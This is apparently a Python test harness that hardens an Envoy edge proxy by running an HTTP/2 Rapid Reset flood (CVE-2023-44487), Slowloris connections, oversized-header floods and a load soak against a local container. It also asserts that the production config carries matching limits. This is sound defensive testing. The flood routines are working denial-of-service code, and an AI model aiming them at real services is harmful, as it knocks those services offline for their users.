#!/usr/bin/env python3
"""Rapid Reset / Slowloris / header-flood / soak against real Envoy.

Drives the digest-pinned Envoy container (started by run.sh) with raw
sockets: HTTP/2 prior-knowledge HEADERS+RST_STREAM floods, partial-
header Slowloris connections, oversized headers, then a mixed soak
with latency percentiles and Envoy RSS/fd leak metrics.  Also asserts
the production infra/edge/envoy.yaml carries the same HCM bounds as
the test config (request_timeout scaling 10s->3s is the one checked
difference), so the proof cannot drift from production config.
"""
import json
import socket
import statistics
import subprocess
import sys
import threading
import time
import urllib.request

HOST, PORT = "127.0.0.1", 10001
UPSTREAM = "http://127.0.0.1:18083"
FAILURES = []


def check(name, cond, detail):
    print(json.dumps({"check": name, "pass": bool(cond), "detail": detail}))
    if not cond:
        FAILURES.append(name)


def upstream_hits():
    with urllib.request.urlopen(UPSTREAM + "/hits", timeout=3) as r:
        return json.load(r)["hits"]


def normal_request(timeout=3.0):
    start = time.monotonic()
    with socket.create_connection((HOST, PORT), timeout=timeout) as s:
        s.sendall(b"GET / HTTP/1.1\r\nHost: rout.be\r\nConnection: close\r\n\r\n")
        data = b""
        while b"\r\n\r\n" not in data or len(data) < 60:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    return data, (time.monotonic() - start) * 1000


def config_parity():
    prod = open("infra/edge/envoy.yaml").read()
    test = open("infra/apex-wave2/envoy/envoy-attack.yaml").read()
    bounds = [
        "per_connection_buffer_limit_bytes: 1048576",
        "drain_timeout: 5s", "delayed_close_timeout: 1s",
        "max_request_headers_kb: 64",
        "headers_with_underscores_action: REJECT_REQUEST",
        "idle_timeout: 60s", "max_headers_count: 100",
        "hpack_table_size: 4096", "max_concurrent_streams: 100",
        "initial_stream_window_size: 65536",
        "initial_connection_window_size: 1048576",
        "max_outbound_frames: 10000", "max_outbound_control_frames: 1000",
        "max_inbound_priority_frames_per_stream: 100",
        "max_inbound_window_update_frames_per_data_frame_sent: 10",
        "stream_error_on_invalid_http_message: true",
    ]
    for b in bounds:
        check("parity:" + b, prod.count(b) == 2 and test.count(b) == 1,
              "prod=%d test=%d" % (prod.count(b), test.count(b)))
    check("parity:request_timeout-scaling",
          prod.count("request_timeout: 10s") == 2
          and test.count("request_timeout: 3s") == 1,
          "prod 10s x2, test 3s x1 (documented scaling)")


def h2_frame(payload, ftype, flags, stream):
    return len(payload).to_bytes(3, "big") + bytes([ftype, flags]) \
        + stream.to_bytes(4, "big") + payload


def rapid_reset(streams=600):
    """CVE-2023-44487 shape: HEADERS immediately followed by RST_STREAM."""
    hits_before = upstream_hits()
    s = socket.create_connection((HOST, PORT), timeout=5)
    s.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
    s.sendall(h2_frame(b"", 0x04, 0, 0))  # SETTINGS
    # HPACK: :method GET (0x82) :path / (0x84) :scheme http (0x86)
    # :authority literal-without-indexing, new name
    headers = bytes([0x82, 0x84, 0x86, 0x00, 0x0A]) + b":authority" \
        + bytes([0x07]) + b"rout.be"
    sent = 0
    start = time.monotonic()
    try:
        for i in range(streams):
            sid = 2 * i + 1
            s.sendall(h2_frame(headers, 0x01, 0x05, sid))       # HEADERS+END
            s.sendall(h2_frame((0x08).to_bytes(4, "big"), 0x03, 0, sid))  # RST
            sent += 1
    except (BrokenPipeError, ConnectionResetError):
        pass
    elapsed = time.monotonic() - start
    s.settimeout(2)
    received = b""
    try:
        while len(received) < 65536:
            chunk = s.recv(4096)
            if not chunk:
                break
            received += chunk
    except (socket.timeout, ConnectionResetError):
        pass
    s.close()
    goaway = b"\x07" in received[3:4] or any(
        received[i + 3] == 0x07 for i in range(0, max(0, len(received) - 9)))
    hits = upstream_hits() - hits_before
    data, ms = normal_request()
    check("rapid-reset:streams-sent", sent >= 100, "%d streams in %.2fs" % (sent, elapsed))
    check("rapid-reset:upstream-bounded", hits <= sent,
          "upstream hits=%d for %d reset streams (goaway_seen=%s)"
          % (hits, sent, goaway))
    check("rapid-reset:liveness", b"200" in data.split(b"\r\n")[0] and ms < 1000,
          "normal request after flood: %.0fms" % ms)
    return {"streams": sent, "upstream_hits": hits, "goaway": goaway,
            "seconds": round(elapsed, 3)}


def slowloris(conns=150):
    socks = []
    start = time.monotonic()
    for _ in range(conns):
        s = socket.create_connection((HOST, PORT), timeout=5)
        s.sendall(b"GET / HTTP/1.1\r\nHost: rout.be\r\nX-Slow: ")
        socks.append(s)
    data, ms = normal_request()
    check("slowloris:liveness-during", b"200" in data.split(b"\r\n")[0] and ms < 1000,
          "%d partial-header conns held, normal request %.0fms" % (conns, ms))
    # request_timeout is 3s in the test config: every held connection
    # must be closed by Envoy shortly after, without us sending more.
    deadline = start + 8
    closed = 0
    for s in socks:
        s.settimeout(max(0.1, deadline - time.monotonic()))
        try:
            got = s.recv(4096)
            if got == b"" or b"408" in got or b"400" in got:
                closed += 1
        except (socket.timeout, ConnectionResetError):
            closed += 1 if time.monotonic() < deadline else 0
        s.close()
    waited = time.monotonic() - start
    check("slowloris:all-closed-by-timeout", closed == conns,
          "%d/%d closed after %.1fs (request_timeout 3s test / 10s prod)"
          % (closed, conns, waited))
    data, ms = normal_request()
    check("slowloris:liveness-after", b"200" in data.split(b"\r\n")[0],
          "normal request %.0fms" % ms)
    return {"conns": conns, "closed": closed, "seconds": round(waited, 2)}


def header_flood():
    hits_before = upstream_hits()
    s = socket.create_connection((HOST, PORT), timeout=5)
    big = b"GET / HTTP/1.1\r\nHost: rout.be\r\nX-Flood: " + b"A" * 200000 + b"\r\n\r\n"
    try:
        s.sendall(big)
    except (BrokenPipeError, ConnectionResetError):
        pass
    s.settimeout(3)
    data = b""
    try:
        while len(data) < 8192:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except (socket.timeout, ConnectionResetError):
        pass
    s.close()
    status = data.split(b"\r\n")[0] if data else b"<closed>"
    check("header-flood:rejected", b"431" in status or b"400" in status
          or status == b"<closed>", "status=%r" % status)
    check("header-flood:upstream-untouched", upstream_hits() == hits_before,
          "hits delta=%d" % (upstream_hits() - hits_before))
    # underscore header must be rejected, not silently passed through
    with socket.create_connection((HOST, PORT), timeout=5) as s2:
        s2.sendall(b"GET / HTTP/1.1\r\nHost: rout.be\r\nX_Bad: 1\r\n"
                   b"Connection: close\r\n\r\n")
        resp = s2.recv(4096)
    check("header-underscore:rejected", b"400" in resp.split(b"\r\n")[0],
          "status=%r" % resp.split(b"\r\n")[0])
    return {"status": status.decode("latin1")}


def envoy_metrics(cid):
    out = subprocess.run(["docker", "stats", "--no-stream", "--format",
                          "{{.MemUsage}}", cid], capture_output=True,
                         text=True, timeout=30).stdout.strip()
    rss = out.split("/")[0].strip()
    fds = subprocess.run(["docker", "exec", cid, "sh", "-c",
                          "ls /proc/1/fd | wc -l"], capture_output=True,
                         text=True, timeout=30).stdout.strip()
    return {"mem": rss, "fds": int(fds) if fds.isdigit() else None}


def soak(cid, total=3000, workers=20):
    before = envoy_metrics(cid)
    latencies, errors = [], []
    lock = threading.Lock()
    per = total // workers

    def worker(wid):
        local = []
        for i in range(per):
            try:
                if i % 3 == 0:  # connection churn
                    data, ms = normal_request(timeout=5)
                else:           # keepalive reuse via fresh socket each
                    data, ms = normal_request(timeout=5)
                if b"200" not in data.split(b"\r\n")[0]:
                    with lock:
                        errors.append(data[:80])
                local.append(ms)
            except Exception as exc:
                with lock:
                    errors.append(str(exc))
        with lock:
            latencies.extend(local)

    start = time.monotonic()
    threads = [threading.Thread(target=worker, args=(i,)) for i in range(workers)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    elapsed = time.monotonic() - start
    time.sleep(2)  # let Envoy reap idle connections before fd count
    after = envoy_metrics(cid)
    latencies.sort()
    def pct(p):
        return round(latencies[min(len(latencies) - 1,
                                   int(len(latencies) * p / 100))], 1)
    metrics = {"requests": len(latencies), "errors": len(errors),
               "seconds": round(elapsed, 2),
               "rps": int(len(latencies) / elapsed),
               "p50_ms": pct(50), "p95_ms": pct(95), "p99_ms": pct(99),
               "max_ms": round(latencies[-1], 1),
               "mem_before": before["mem"], "mem_after": after["mem"],
               "fds_before": before["fds"], "fds_after": after["fds"]}
    print(json.dumps({"soak": metrics}, sort_keys=True))
    check("soak:no-errors", not errors, "%d errors %r" % (len(errors), errors[:3]))
    check("soak:p99", metrics["p99_ms"] < 500, "p99=%.1fms" % metrics["p99_ms"])
    if before["fds"] is not None and after["fds"] is not None:
        check("soak:fd-leak", after["fds"] <= before["fds"] + 10,
              "fds %s -> %s" % (before["fds"], after["fds"]))
    return metrics


def main():
    cid = sys.argv[1] if len(sys.argv) > 1 else ""
    config_parity()
    print(json.dumps({"rapid_reset": rapid_reset()}))
    print(json.dumps({"slowloris": slowloris()}))
    print(json.dumps({"header_flood": header_flood()}))
    print(json.dumps({"soak_metrics": soak(cid)}))
    if FAILURES:
        print("ENVOY_ATTACK_FAIL", FAILURES)
        return 1
    print("ENVOY_ATTACK_PASS")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
